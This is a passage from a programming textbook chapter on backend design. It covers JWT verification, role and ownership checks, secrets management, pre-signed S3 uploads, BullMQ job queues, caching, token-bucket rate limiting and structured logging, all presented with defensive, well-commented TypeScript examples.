  const [header, body, signature] = token.split(".");
  const expected = createHmac("sha256", secret).update(`${header}.${body}`).digest();
  const given = Buffer.from(signature ?? "", "base64url");
  if (given.length !== expected.length || !timingSafeEqual(given, expected)) {
    throw new Error("Invalid signature");          // someone changed the token
  }
  const claims = JSON.parse(Buffer.from(body, "base64url").toString());
  if (claims.exp < Math.floor(Date.now() / 1000)) throw new Error("Token expired");
  return claims;
}

const secret = "a-long-random-secret-from-env";
const token = sign({ sub: 17, role: "donor" }, secret, 900);   // 15 minutes
console.log(verify(token, secret));        // { sub: 17, role: 'donor', iat: ..., exp: ... }

// An attacker edits the payload to become admin but cannot recompute the signature
const [h, , s] = token.split(".");
const forged = `${h}.${b64url(JSON.stringify({ sub: 17, role: "admin", exp: 9999999999 }))}.${s}`;
try {
  verify(forged, secret);
} catch (e) {
  console.log((e as Error).message);       // Invalid signature
}
```

The standard claims you will see: `sub` (subject: the user ID), `iat` (issued at), `exp` (expiry), `iss` (issuer) and `aud` (audience). All times are seconds since 1970.

> **Common mistake:** Putting too much in the token, such as the full user profile, permissions list and phone number. The token is sent with every request (wasting bandwidth), anyone can read it, and it goes stale: if an admin removes a user's role, the old role stays in the token until it expires. Keep tokens small: `sub`, a role or two, and the standard claims. Load anything else from the database.

### Where each client keeps its tokens

| Client | Recommended storage | Avoid |
|---|---|---|
| Flutter (Android, iOS) | `flutter_secure_storage` (Android Keystore, iOS Keychain) | `shared_preferences` (plain text on disk) |
| Next.js / browser | `HttpOnly`, `Secure`, `SameSite` cookies set by the server | `localStorage` (any XSS bug can read it) |
| Server to server | Environment variables or a secret manager | Hard-coded in source code |

### Authorisation: roles and ownership

**Role-based access control (RBAC)** gives each user one or more **roles**, and each role a set of permissions. BloodBridge might have `donor`, `hospital_staff` and `admin`.

| Action | donor | hospital_staff | admin |
|---|---|---|---|
| Update own donor profile | yes | no | yes |
| Create a blood request | no | yes | yes |
| See donors' phone numbers | no | only for accepted matches | yes |
| Verify a hospital account | no | no | yes |

In NestJS, a custom decorator marks which roles a route needs, and a **guard** checks it before the controller runs:

```typescript
// src/auth/roles.decorator.ts
import { SetMetadata } from "@nestjs/common";

export type Role = "donor" | "hospital_staff" | "admin";
export const ROLES_KEY = "roles";
export const Roles = (...roles: Role[]) => SetMetadata(ROLES_KEY, roles);
```

```typescript
// src/auth/roles.guard.ts
import { CanActivate, ExecutionContext, Injectable } from "@nestjs/common";
import { Reflector } from "@nestjs/core";
import { ROLES_KEY, Role } from "./roles.decorator";

@Injectable()
export class RolesGuard implements CanActivate {
  constructor(private readonly reflector: Reflector) {}

  canActivate(context: ExecutionContext): boolean {
    // Read the roles written by @Roles(...) on the method or the class
    const required = this.reflector.getAllAndOverride<Role[]>(ROLES_KEY, [
      context.getHandler(),
      context.getClass(),
    ]);
    if (!required) return true;                       // no @Roles: any logged-in user
    const { user } = context.switchToHttp().getRequest(); // set earlier by the JWT guard
    return required.some((role) => user?.roles?.includes(role)); // false → 403
  }
}
```

```typescript
// src/requests/requests.controller.ts (extract)
@Post()
@UseGuards(JwtAuthGuard, RolesGuard)   // first authenticate, then check roles
@Roles("hospital_staff", "admin")
create(@Body() dto: CreateRequestDto, @CurrentUser() user: AuthUser) {
  return this.requests.create(dto, user.id);
}
```

Roles are not enough on their own. A hospital staff member may edit blood requests, but only **their own hospital's** requests. This **ownership check** must happen in the service, with the resource loaded from the database:

```typescript
// src/requests/requests.service.ts (extract)
async update(requestId: string, dto: UpdateRequestDto, user: AuthUser) {
  const request = await this.repo.findById(requestId);
  if (!request) throw new NotFoundException();
  // Ownership: the role says "may edit requests", this line says "THIS request"
  if (request.hospitalId !== user.hospitalId && !user.roles.includes("admin")) {
    throw new ForbiddenException();
  }
  return this.repo.update(requestId, dto);
}
```

> **Common mistake:** Checking only that the user is logged in, then trusting the ID in the URL. `PATCH /requests/8812` works for request 8812, so an attacker tries 8813, 8814, and edits other hospitals' requests. This is called **IDOR** (insecure direct object reference) and is part of the number-one OWASP risk, Broken Access Control (section 9.15). Every endpoint that takes an ID must check that the current user may access **that** record. A useful habit: query with both conditions, `where: { id, hospitalId: user.hospitalId }`.

> **Difference:** **RBAC vs ABAC.** **Role-based** access control decides by the user's role ("admins may delete"). **Attribute-based** access control decides by attributes of the user, the resource and the situation ("staff may edit requests whose `hospitalId` matches their own, while the request is still open"). Real apps use RBAC for broad rules and attribute checks, like the ownership check above, for specific records.

### Logging in with Google and others

Many apps also offer "Continue with Google". This uses **OAuth 2.0** and **OpenID Connect (OIDC)**: the user logs in on Google's page, Google sends your app proof of identity (an **ID token**), your server verifies it, then issues **your own** access and refresh tokens as usual. You never see the user's Google password. Services such as Firebase Auth, Auth.js (for Next.js), Auth0 and Clerk handle much of this for you. Chapter 21 covers Firebase Auth and Chapter 17 covers Auth.js.

> **In one line:** Authentication proves who the user is with a slow salted hash and short-lived tokens; authorisation checks, on every request, that this user may do this action on this record.

> **Looking ahead:** Apple, Google and Microsoft all support **passkeys**, a way to log in with a key pair stored on the user's device and unlocked with a fingerprint, face or PIN. The server stores only a public key, so a database leak reveals nothing an attacker can log in with, and passkeys cannot be typed into a fake phishing site. Expect more apps to offer passkeys first and passwords as a fallback, and expect clients to start asking for them. Passwords will not disappear quickly, so the hashing in this section still matters. What to learn now: understand public-key signatures at a basic level and learn how WebAuthn registration and login flows work, so that adding passkeys to a NestJS or Flutter app feels familiar.

## 9.7 Environments, configuration and secrets

### Environments

Your code runs in several places, each called an **environment**. Each has its own database, its own keys and its own URL.

| Environment | Who uses it | Data | Example URL |
|---|---|---|---|
| **Local** (development) | You, on your laptop | Fake seed data | `http://localhost:3000` |
| **Test** | Automated tests in CI | Created and destroyed per test run | none |
| **Staging** | The team and the client, before release | A realistic copy, no real personal data | `https://staging-api.bloodbridge.pk` |
| **Production** | Real users | Real data, backed up | `https://api.bloodbridge.pk` |

Staging should be as close to production as possible: the same Docker image, the same database version, the same kind of hosting. Its purpose is to catch problems that only appear when everything is deployed together, such as a missing environment variable or a migration that fails on real data.

> **Difference:** **staging vs production.** **Staging** is a dress rehearsal: identical setup, but mistakes there harm nobody. **Production** is the live show with real users and real data. Every change goes to staging first. A staging environment that differs from production (different database version, missing Redis) gives false confidence.

### Configuration lives outside the code

> **The problem it solved:** Developers used to keep database passwords and server addresses inside the source code, with different copies for each environment. Changing a password meant a new release, and anyone with the code had every secret. In 2011 engineers at Heroku published **The Twelve-Factor App**, a set of rules for building cloud apps. Factor III says: **store configuration in the environment**. The same build runs everywhere; only the environment variables change.

The same Docker image runs in staging and production. What differs is the environment it receives:

```ini
# .env.example   (committed: documents every variable, no real values)
NODE_ENV=development
PORT=3000
DATABASE_URL=postgresql://bloodbridge:password@localhost:5432/bloodbridge
REDIS_URL=redis://localhost:6379
JWT_ACCESS_SECRET=change-me-to-64-random-hex-characters
JWT_ACCESS_TTL=15m
S3_BUCKET=bloodbridge-dev-uploads
FCM_PROJECT_ID=bloodbridge-dev
```

The real `.env` stays on each machine and is listed in `.gitignore` (Chapter 8). In staging and production, variables are set in the hosting dashboard (Railway, Vercel, Render) or injected from a secret manager.

### Validate configuration at start-up

A missing variable should stop the app **immediately** with a clear message, not crash on the first request that happens to need it. Zod (Chapter 15) makes this short:

```typescript
// src/config.ts   (npm i zod)
import { z } from "zod";

// Describe every setting the app needs, with its type and rules
const EnvSchema = z.object({
  NODE_ENV: z.enum(["development", "test", "staging", "production"]),
  PORT: z.coerce.number().int().default(3000),        // env values are strings; coerce
  DATABASE_URL: z.url(),
  REDIS_URL: z.url(),
  JWT_ACCESS_SECRET: z.string().min(32),              // refuse weak secrets
  JWT_ACCESS_TTL: z.string().default("15m"),
  S3_BUCKET: z.string().min(1),
});

// Fail at start-up, not at 3 a.m. when the first request needs the value
const parsed = EnvSchema.safeParse(process.env);
if (!parsed.success) {
  console.error("Invalid environment:", z.flattenError(parsed.error).fieldErrors);
  process.exit(1);
}

export const config = parsed.data;                    // fully typed from here on
```

Running it with no variables prints exactly which ones are missing or invalid, then exits with code 1, so the deployment fails loudly and the old version keeps running. NestJS offers the same through `@nestjs/config` with a `validate` function (Chapter 23).

```bash
# Generate a strong secret for JWT_ACCESS_SECRET
openssl rand -hex 32
```

### Secrets

A **secret** is any configuration value that gives access to something: database passwords, JWT signing keys, the OpenAI API key, the FCM service account JSON, S3 access keys.

- Secrets live in environment variables or a **secret manager** (AWS Secrets Manager, Google Secret Manager, Doppler, Infisical, HashiCorp Vault), never in Git.
- Each environment has **different** secrets. A leaked staging key must not open production.
- Give each secret the **least privilege** it needs: the API's database user does not need permission to drop tables; the S3 key for uploads should only reach one bucket.
- **Rotate** secrets (replace them with new ones) when someone leaves the team or when a leak is suspected.

> **Warning:** Anything sent to a client is public. In Next.js, every variable starting with `NEXT_PUBLIC_` is copied into the JavaScript bundle that browsers download. In Flutter, values passed with `--dart-define` are compiled into the app and can be extracted from the APK. An OpenAI key placed in either is stolen within days and can cost hundreds of dollars. Secret keys belong on the server only; the client calls **your** API, and your API calls OpenAI.

> **Real-world example:** ScamShield AI must never ship its OpenAI key in the Flutter app. The app sends the suspicious message to the FastAPI backend; FastAPI reads `OPENAI_API_KEY` from its environment, calls OpenAI, and returns only the verdict. The backend can also rate-limit each user, which a key inside the app could never do.

> **In one line:** One build runs in every environment; the environment supplies the configuration, secrets stay on servers, and the app refuses to start if its configuration is invalid.

## 9.8 File uploads and object storage

Users upload profile photos, ID documents, prescriptions, medical reports and screenshots. Where should those files go?

### Why not the database or the server's disk?

- **In the database** (as a `bytea` column): every backup becomes huge, queries that touch the table slow down, and the database, your most expensive and hardest-to-scale component, ends up serving images.
- **On the API server's disk**: if you run two API instances, a file uploaded to instance 1 does not exist on instance 2. On most platforms (Railway, Render, containers in general) the local disk is wiped on every deploy.

The standard answer is **object storage**.

> **The problem it solved:** Storing large amounts of files reliably used to mean buying storage hardware, managing disks and planning backups. In 2006 Amazon launched **S3** (Simple Storage Service): an internet service where you store any number of files of almost any size, pay per gigabyte, and Amazon keeps several copies for durability. Its API became a de facto standard; Cloudflare R2, DigitalOcean Spaces, Backblaze B2, Google Cloud Storage (with its interoperability mode) and the self-hosted MinIO all speak the same S3 API.

Object storage has three simple concepts:

| Concept | Meaning | Example |
|---|---|---|
| **Bucket** | A named container for objects, with its own permissions | `bloodbridge-prod-uploads` |
| **Key** | The object's full name inside the bucket; slashes look like folders | `donors/7f3a.../id-front.jpg` |
| **Object** | The file's bytes plus metadata (content type, size) | a 240 KB JPEG |

The database stores only the **key** (a short string). The file lives in the bucket.

### The pre-signed URL flow

The simple approach is to upload the file to your API, which then uploads it to S3. This doubles the traffic and keeps an API connection busy for the whole slow mobile upload. The professional approach lets the client upload **directly** to S3 with a **pre-signed URL**: a temporary URL, signed with your server's credentials, that allows exactly one action (put this key, with this content type) for a few minutes.

```text
 1. App ── POST /uploads/donor-id {contentType: "image/jpeg", size} ─► API
          API checks: logged in? allowed type? size under 5 MB?
          API creates key  donors/<userId>/<uuid>.jpg
          API signs a PUT URL valid for 5 minutes
 2. App ◄─ {uploadUrl, key} ─────────────────────────────────────── API
 3. App ── PUT <uploadUrl>  (file bytes) ────────────────────────► S3
 4. App ── POST /donors/me/id-document {key} ────────────────────► API
          API confirms the object exists, saves key in PostgreSQL
 5. Later: API creates a short-lived GET URL for staff who may view it
```

```typescript
// src/uploads/uploads.service.ts
// npm i @aws-sdk/client-s3 @aws-sdk/s3-request-presigner
import { Injectable, BadRequestException } from "@nestjs/common";
import { S3Client, PutObjectCommand, GetObjectCommand } from "@aws-sdk/client-s3";
import { getSignedUrl } from "@aws-sdk/s3-request-presigner";
import { randomUUID } from "node:crypto";

const ALLOWED = new Map([["image/jpeg", "jpg"], ["image/png", "png"], ["application/pdf", "pdf"]]);
const MAX_BYTES = 5 * 1024 * 1024;

@Injectable()
export class UploadsService {
  // Credentials come from the environment (AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY)
  private readonly s3 = new S3Client({ region: process.env.AWS_REGION });
  private readonly bucket = process.env.S3_BUCKET!;

  async createUploadUrl(userId: string, contentType: string, size: number) {
    const ext = ALLOWED.get(contentType);
    if (!ext) throw new BadRequestException("File type not allowed");
    if (size > MAX_BYTES) throw new BadRequestException("File too large");

    // The SERVER chooses the key: the client never picks paths
    const key = `donors/${userId}/${randomUUID()}.${ext}`;
    const command = new PutObjectCommand({
      Bucket: this.bucket,
      Key: key,
      ContentType: contentType,
      ContentLength: size,                 // part of the signature
    });
    const uploadUrl = await getSignedUrl(this.s3, command, { expiresIn: 300 }); // 5 minutes
    return { uploadUrl, key };
  }

  // Private files are read through short-lived URLs, never a public bucket
  async createViewUrl(key: string) {
    const command = new GetObjectCommand({ Bucket: this.bucket, Key: key });
    return getSignedUrl(this.s3, command, { expiresIn: 60 });
  }
}
```

> **Difference:** **public vs private objects.** **Public** objects (a hospital's logo, a blog image) can be served to anyone, ideally through a **CDN** so they load quickly everywhere. **Private** objects (ID cards, medical reports) stay in a bucket with public access blocked and are viewed only through short-lived signed URLs created after an authorisation check. Mixing them in one public bucket is how medical documents end up on search engines.

> **Warning:** Never trust the file name, extension or `Content-Type` the client sends. Generate the key yourself, limit size and type, and for images consider re-encoding them on the server (with a library such as `sharp`) to strip hidden metadata, including the GPS location many phones embed in photos. Files that will be shown to other users should be scanned or processed before they are trusted.

> **Tip:** For small apps, services such as Cloudinary or UploadThing, or Firebase Storage, wrap all of this, including image resizing. They are fine choices. The concepts (server-side checks, direct uploads, private vs public) stay the same.

> **In one line:** Files go to object storage, the database keeps only their keys, and clients upload directly with short-lived pre-signed URLs that the server issues after checking the request.

## 9.9 Background jobs and queues

Some work is too slow, too unreliable or too large to do while the user waits for an HTTP response:

- Sending push notifications to 300 nearby donors.
- Sending emails and SMS (external services can take seconds or fail).
- Resizing uploaded images, generating PDFs, exporting reports.
- Calling the OpenAI API for long analyses.
- Nightly clean-up, reminders ("you can donate again from tomorrow").

> **The problem it solved:** If the API sends 300 notifications inside the request handler, the hospital waits 20 seconds for a response, the request may time out halfway through (so half the donors are notified and the hospital retries, notifying them twice), and a slow SMS provider can exhaust your API's connections. **Message queues** have been used in enterprise systems since the 1990s (IBM MQ, later RabbitMQ and Amazon SQS) to decouple "accepting work" from "doing work". In the Node.js world, Redis-based queues such as Bull and its successor **BullMQ** made this easy for everyday apps.

A **queue** is a list of **jobs** waiting to be processed. A **producer** (your API) adds jobs. One or more **workers** (separate processes) take jobs and run them. If a job fails, it is retried later.

```text
 API (producer)                 Redis (the queue)           Worker processes
┌──────────────┐  add job    ┌─────────────────────┐  take  ┌────────────┐
│ POST         │────────────►│ waiting: ▢ ▢ ▢ ▢ ▢  │───────►│ worker 1   │
│ /requests    │             │ active:  ▣ ▣        │        └─────┬──────┘
│ returns 201  │             │ failed:  ▢ (retry)  │───────►┌─────┴──────┐
│ in ~80 ms    │             │ completed: ✓ ✓ ✓    │        │ worker 2   │
└──────────────┘             └─────────────────────┘        └─────┬──────┘
                                                                  ▼
                                                            FCM, email, SMS
```

> **Analogy:** The doctor does not test the blood sample in the consulting room while the patient waits. She labels it and puts it in the lab tray. Lab staff take samples from the tray one by one. If a machine fails, the sample goes back into the tray and is tested again. The doctor is free to see the next patient straight away.

### BullMQ: producer and worker

```typescript
// src/queues/notify.queue.ts   (npm i bullmq)
import { Queue } from "bullmq";

export const connection = { host: process.env.REDIS_HOST ?? "localhost", port: 6379 };

export type NotifyDonorsJob = { requestId: string };

export const notifyQueue = new Queue<NotifyDonorsJob>("notify-donors", { connection });

// Called by RequestsService right after the request is saved
export async function enqueueNotifyDonors(requestId: string) {
  await notifyQueue.add(
    "blood-request",                       // job name
    { requestId },                         // job data: keep it small, pass IDs not objects
    {
      jobId: `notify-${requestId}`,        // the same request is never queued twice
      attempts: 5,                         // retry up to 5 times
      backoff: { type: "exponential", delay: 2000 }, // wait 2 s, 4 s, 8 s, 16 s
      removeOnComplete: 1000,              // keep the last 1000 finished jobs
      removeOnFail: 5000,
    },
  );
}
```

```typescript
// src/workers/notify.worker.ts   (run as its own process: node dist/workers/notify.worker.js)
import { Worker } from "bullmq";
import { connection, type NotifyDonorsJob } from "../queues/notify.queue";
import { findDonorsToNotify, markNotified, sendPush } from "./notify.deps"; // your own helpers

const worker = new Worker<NotifyDonorsJob>(
  "notify-donors",
  async (job) => {
    const donors = await findDonorsToNotify(job.data.requestId); // skips already-notified
    for (const donor of donors) {
      await sendPush(donor.fcmToken, "Urgent: O− blood needed 4 km away");
      await markNotified(job.data.requestId, donor.id);         // makes retries safe
      await job.updateProgress(donor.id);
    }
    return { notified: donors.length };
  },
  { connection, concurrency: 10 },           // up to 10 jobs at once in this process
);

worker.on("failed", (job, err) => {
  console.error(`job ${job?.id} failed (attempt ${job?.attemptsMade}):`, err.message);
});
```

NestJS wraps BullMQ in the `@nestjs/bullmq` package with `@Processor` classes (Chapter 24). The concepts are identical.

### Making jobs safe to retry: idempotency

A job can run **more than once**: a worker can crash after sending half the notifications, or a network error can hide the fact that a job actually succeeded. So every job must be **idempotent**: running it twice must have the same effect as running it once.

In the worker above, `markNotified` records each donor in a `request_notifications` table with a unique constraint on `(request_id, donor_id)`, and `findDonorsToNotify` skips donors already in it. A retry continues where the failed attempt stopped instead of notifying everyone again.

> **Difference:** **synchronous vs asynchronous processing.** **Synchronous** work happens inside the request; the user waits and gets the final result in the response. **Asynchronous** (background) work is accepted now and done later; the response says "accepted" (often `202 Accepted` or `201 Created` with a status field) and the client learns the outcome later through polling, a WebSocket event or a push notification. Use synchronous for fast work the user needs immediately, asynchronous for anything slow, unreliable or large.

> **Difference:** **queue vs cron job.** A **queue** handles work triggered by **events** ("a request was created, notify donors"). A **cron job** handles work triggered by **time** ("every night at 02:00, remind donors whose cooldown ended"). BullMQ supports both: repeatable jobs act like cron. In NestJS, `@nestjs/schedule` provides `@Cron()` for simple scheduled tasks.

> **Common mistake:** Putting whole objects in the job data, such as the full request with donor list. The data may be out of date by the time the job runs, and large payloads fill Redis memory. Put **IDs** in the job and load fresh data from the database inside the worker.

Jobs that fail on every attempt end up in the **failed** set, which acts as a **dead-letter queue**. Someone (or an alert) must look at it. A failed job you never look at is a donor who was never notified.

> **In one line:** A queue lets the API accept work instantly and lets separate workers do it later, with retries, so every job must be safe to run twice.

> **Looking ahead:** AI features are making background jobs more common in ordinary apps. A call to a language model can take many seconds, fail on rate limits and cost money on every retry, and an AI agent may run a chain of such calls for minutes. Expect more systems to treat AI work as queued jobs with progress updates sent to the client, and expect wider use of "durable execution" tools that save each step so a long task can resume after a crash. The rules in this section, idempotency, retries with backoff and a dead-letter queue, apply directly. What to learn now: build one feature end to end with BullMQ or a similar queue, including retries and a job that is safe to run twice.

## 9.10 Caching layers

A **cache** keeps a copy of data somewhere faster, so repeated requests do not repeat expensive work. You met browser caching and CDNs in section 2.16. A full-stack system has several cache layers, from the user's device to the database.

| Layer | Where | What it caches | Controlled by |
|---|---|---|---|
| **Client memory** | Flutter state, TanStack Query, Riverpod | API responses for the current session | Your client code |
| **Client disk** | Hive, Drift, browser HTTP cache | Data for offline use and fast start | Client code, `Cache-Control` |
| **CDN** | Edge servers worldwide | Images, JS, CSS, public pages | `Cache-Control`, CDN rules |
| **Application cache** | Redis, or memory in the API process | Results of expensive queries or API calls | Your server code |
| **Database** | PostgreSQL shared buffers | Recently used table and index pages | PostgreSQL itself |

> **Analogy:** The whiteboard at the nurses' station lists today's available beds. Nurses glance at it instead of walking to the records room every time. But if a bed is taken and nobody updates the whiteboard, someone is sent to an occupied bed. Caching is easy; keeping the cache **correct** is the hard part.

### Cache-aside: the pattern you will use most

In **cache-aside** (also called lazy loading), the application checks the cache first. On a **hit**, it returns the cached value. On a **miss**, it loads from the database, stores the result in the cache with a **TTL** (time to live), and returns it.

```typescript
// cache.ts   a minimal in-memory version, to see the pattern
type Entry<T> = { value: T; expiresAt: number };
const store = new Map<string, Entry<unknown>>();

// Look in the cache first; on a miss, load and remember
export async function cached<T>(key: string, ttlMs: number, load: () => Promise<T>): Promise<T> {
  const hit = store.get(key);
  if (hit && hit.expiresAt > Date.now()) return hit.value as T;  // cache hit
  const value = await load();                                    // cache miss: go to the DB
  store.set(key, { value, expiresAt: Date.now() + ttlMs });
  return value;
}

export function invalidate(key: string): void {
  store.delete(key);                                             // call after every write
}

let dbCalls = 0;
const loadStats = async () => { dbCalls++; return { donors: 1200 }; };
await cached("stats", 60_000, loadStats);
await cached("stats", 60_000, loadStats);
console.log("db calls:", dbCalls);   // 1: the second call was a hit
invalidate("stats");
await cached("stats", 60_000, loadStats);
console.log("db calls:", dbCalls);   // 2: invalidation forced a reload
```

An in-memory `Map` works for one process only. With two API instances, each has its own copy, and invalidating on one leaves the other stale. That is why production systems use **Redis**, one cache shared by all instances:

```typescript
// npm i ioredis
import Redis from "ioredis";
const redis = new Redis(process.env.REDIS_URL!);

export async function cachedJson<T>(key: string, ttlSeconds: number, load: () => Promise<T>) {
  const hit = await redis.get(key);
  if (hit) return JSON.parse(hit) as T;
  const value = await load();
  await redis.set(key, JSON.stringify(value), "EX", ttlSeconds); // EX = expire after N seconds
  return value;
}

// Usage: cache the public "donors per city" statistics for 5 minutes
// const stats = await cachedJson("stats:donors-per-city", 300, () => repo.countByCity());
```

### The hard part: invalidation and stale data

There is a well-known joke, usually credited to Phil Karlton: "There are only two hard things in computer science: cache invalidation and naming things." When the real data changes, the cached copy is **stale** until it expires or is deleted. You have three tools:

- **Short TTL.** Accept data up to N seconds old. Simple, and fine for statistics, search results and public listings.
- **Delete on write.** After updating a record, delete its cache key (`invalidate("donor:42")`), so the next read reloads it.
- **Versioned keys.** Include a version or `updatedAt` in the key, so new data automatically uses a new key.

> **Common mistake:** Caching data that must never be stale or must never be shared. A cached "is this donor eligible?" answer can let someone donate inside the 90-day cooldown. A cache key that forgets the user ID (`"profile"` instead of `"profile:17"`) shows one user's profile to another. Cache only data where staleness is acceptable, and always include in the key everything the result depends on: user, filters, language, page.

> **Warning:** When a popular key expires, hundreds of requests can miss at the same moment and all hit the database together. This is a **cache stampede**. Defences include slightly random TTLs, letting only one request rebuild the value while others wait or receive the old value, and refreshing hot keys in the background before they expire.

> **Difference:** **cache vs database.** A **database** is the **source of truth**: if it loses data, the data is gone. A **cache** holds **copies**: if Redis restarts empty, the app becomes slower for a minute but nothing is lost. Never store something only in a cache unless losing it is acceptable (rate-limit counters and sessions that users can recreate by logging in again are typical examples).

> **In one line:** A cache keeps copies of expensive answers close to where they are needed; the skill is in choosing what may be stale, for how long, and invalidating it when the truth changes.

> **From the past:** On 23 September 2010 **Facebook** was down for about two and a half hours, its worst outage in over four years at the time. An automated system checked configuration values held in its caches, and when it found an invalid one it replaced it with the value from the database. Someone then changed the value in the database itself to one that was also seen as invalid. Every client saw the bad value, every client went to the database to fix it, and the database cluster was overwhelmed with queries. Failing queries were treated as invalid values too, which caused more queries. Engineers had to take the site offline to break the loop. The lesson: a cache protects the database only while it is working, so plan for what happens when many clients miss at once.

## 9.11 Rate limiting

**Rate limiting** restricts how many requests a client may make in a period of time. Without it, one buggy app version stuck in a retry loop, one scraper, or one attacker trying passwords can overload your API or run up your OpenAI bill.

Typical limits:

| Endpoint | Sensible limit | Why |
|---|---|---|
| `POST /auth/login` | 5 per minute per IP and per account | Stops password guessing (brute force) |
| `POST /auth/otp` | 3 per 10 minutes per phone number | SMS costs money; stops SMS bombing |
| `POST /scan` (ScamShield, calls OpenAI) | 20 per hour per user | Each call costs money |
| Normal API reads | 100 per minute per user | Protects the database |

When a client exceeds the limit, respond with status **`429 Too Many Requests`** and a `Retry-After` header saying how many seconds to wait.

### Algorithms

| Algorithm | How it works | Strength | Weakness |
|---|---|---|---|
| **Fixed window** | Count requests per calendar minute; reset at :00 | Very simple | Allows a burst of 2× the limit across a window boundary |
| **Sliding window** | Count requests in the last 60 seconds from now | Smooth and fair | More memory or calculation |
| **Token bucket** | A bucket holds N tokens, refilled at a steady rate; each request spends one | Allows short bursts, enforces a steady average | Slightly more to explain |

The token bucket is the most widely used. Here it is in full:

```typescript
// ratelimit.ts
export class TokenBucket {
  private tokens: number;
  private lastRefill: number;

  constructor(
    private readonly capacity: number,        // the most requests allowed in a burst
    private readonly refillPerSecond: number, // the steady rate allowed
    private readonly now: () => number = Date.now, // injectable clock, for tests
  ) {
    this.tokens = capacity;                   // start full
    this.lastRefill = now();
  }

  tryTake(): boolean {
    const current = this.now();
    const elapsedSeconds = (current - this.lastRefill) / 1000;
    // Add the tokens earned since the last call, but never above capacity
    this.tokens = Math.min(this.capacity, this.tokens + elapsedSeconds * this.refillPerSecond);
    this.lastRefill = current;

    if (this.tokens >= 1) {
      this.tokens -= 1;                       // spend one token for this request
      return true;
    }
    return false;                             // empty bucket: reject with 429
  }
}

// Test with a fake clock: burst of 5, then 1 request per second
let t = 0;
const bucket = new TokenBucket(5, 1, () => t);
console.log(Array.from({ length: 7 }, () => bucket.tryTake()).join(" "));
// true true true true true false false
t = 2000;                                     // two seconds later: two tokens earned
console.log(bucket.tryTake(), bucket.tryTake(), bucket.tryTake()); // true true false
```

> **Try it:** Run the file with `npx tsx ratelimit.ts`. Change the capacity to 2 and predict the output before running it again. Notice how passing a fake `now` function makes time-based code easy to test (Chapter 10).

Just like the cache, a limiter in process memory only works for one instance. With several instances, keep the counters in **Redis** so all instances share them. In NestJS, `@nestjs/throttler` provides this out of the box, with optional Redis storage:

```typescript
// app.module.ts (extract)   npm i @nestjs/throttler
import { Module } from "@nestjs/common";
import { APP_GUARD } from "@nestjs/core";
import { ThrottlerModule, ThrottlerGuard } from "@nestjs/throttler";

@Module({
  imports: [ThrottlerModule.forRoot([{ ttl: 60_000, limit: 100 }])], // 100 per minute
  providers: [{ provide: APP_GUARD, useClass: ThrottlerGuard }],       // apply everywhere
})
export class AppModule {}

// auth.controller.ts: a stricter limit on one route
// @Throttle({ default: { limit: 5, ttl: 60_000 } })
// @Post("login") login(@Body() dto: LoginDto) { ... }
```

> **Difference:** **rate limiting vs throttling.** People use the words loosely. Strictly, **rate limiting** rejects requests over the limit (`429`), while **throttling** slows them down or queues them. NestJS calls its rate limiter "throttler". In interviews, explaining the difference briefly shows care.

> **Tip:** Behind a load balancer or proxy, every request appears to come from the proxy's IP address, so an IP-based limiter would limit everyone together. Configure your framework to trust the proxy's `X-Forwarded-For` header (in Express: `app.set("trust proxy", 1)`), and prefer limiting logged-in users by **user ID**.

> **In one line:** Rate limiting caps how often each client may call you, protecting your servers, your users' accounts and your bill, and it must use shared storage once you run more than one instance.

> **From the past:** In 2019 the security researcher **Laxman Muthiyah** reported a flaw in **Instagram's** password reset on mobile. Instagram sent a six-digit code to the user's phone, so there were only a million possible codes, and it limited how many guesses could come from one IP address. He showed that by spreading guesses across many machines with different IP addresses, an attacker could try enough codes to take over an account. Facebook, which owns Instagram, fixed the problem and paid him a bug bounty. The lesson for BloodBridge: a rate limit keyed only on IP address does not protect a login or reset code, so also limit attempts per account and make codes expire quickly.

## 9.12 Observability: logs, metrics and traces

Once your system runs on servers you cannot see, you need ways to know what it is doing. **Observability** is the ability to answer "what is happening and why?" from the outside. It has three pillars.

| Pillar | Answers | Example | Tools |
|---|---|---|---|
| **Logs** | What happened, in detail? | `{"level":"error","requestId":"d21f...","msg":"FCM send failed"}` | pino, Winston, journald, Loki, Datadog |
| **Metrics** | How much, how fast, how often? | Requests per second, p95 latency, error rate, queue length | Prometheus, Grafana, CloudWatch |
| **Traces** | Where did the time go in **one** request? | API 220 ms = auth 2 ms + DB 15 ms + OpenAI 190 ms | OpenTelemetry, Jaeger, Honeycomb |

Add **error tracking** (Sentry, Crashlytics for Flutter), which groups crashes and exceptions with stack traces and the user's device details, and **uptime monitoring**, which calls your health endpoint every minute and alerts you when it fails.

### Logs done properly

- **Structured.** Log JSON objects, not sentences, so tools can search and filter: `logger.info({ requestId, userId, ms }, "request finished")`.
- **Levelled.** Use levels so production can show only what matters (Chapter 10 explains each level).
- **Correlated.** Every log line for one request carries the same **request ID** (section 9.5). Pass it to workers inside job data too, so one ID follows the work everywhere.
- **Safe.** Never log passwords, tokens, full card numbers, national ID numbers or OTP codes. pino's `redact` option removes named fields automatically.

```typescript
import pino from "pino";

const logger = pino({
  level: process.env.LOG_LEVEL ?? "info",
  redact: ["req.headers.authorization", "password", "*.token"], // replaced with [Redacted]
});

logger.info({ userId: 17, password: "secret" }, "login attempt");
// {"level":30,...,"userId":17,"password":"[Redacted]","msg":"login attempt"}
```

### Metrics that matter

For any service, start with the **RED** method: **R**ate (requests per second), **E**rrors (failed requests per second), **D**uration (how long requests take). Google's SRE book describes four **golden signals**: latency, traffic, errors and saturation (how full the system is: CPU, memory, connection pool, queue length).

Measure latency in **percentiles**, not averages. The **p95** is the time under which 95% of requests finish. If the average is 80 ms but the p99 is 4 seconds, one user in a hundred is having a terrible experience, and the average hides it completely.

> **Difference:** **logs vs metrics vs traces.** **Logs** are detailed diary entries about individual events; perfect for "what exactly happened to request d21f?". **Metrics** are numbers aggregated over time; cheap to store and perfect for dashboards and alerts ("error rate above 2% for 5 minutes"). **Traces** follow one request across components; perfect for "why was this request slow?". You need all three, but metrics tell you **that** something is wrong, and logs and traces tell you **why**.

> **Real-world example:** In NOX, a dashboard shows "location updates per second" and "Socket.IO connected devices". If connected devices suddenly fall from 8,000 to 2,000 while the API's error rate is normal, the problem is probably the WebSocket path (the load balancer, or a deploy that dropped connections), not the database. Metrics point to the area; logs with device IDs and request IDs show the exact failure.

> **In one line:** Logs say what happened, metrics say how much and how fast, traces say where the time went, and request IDs tie them together.

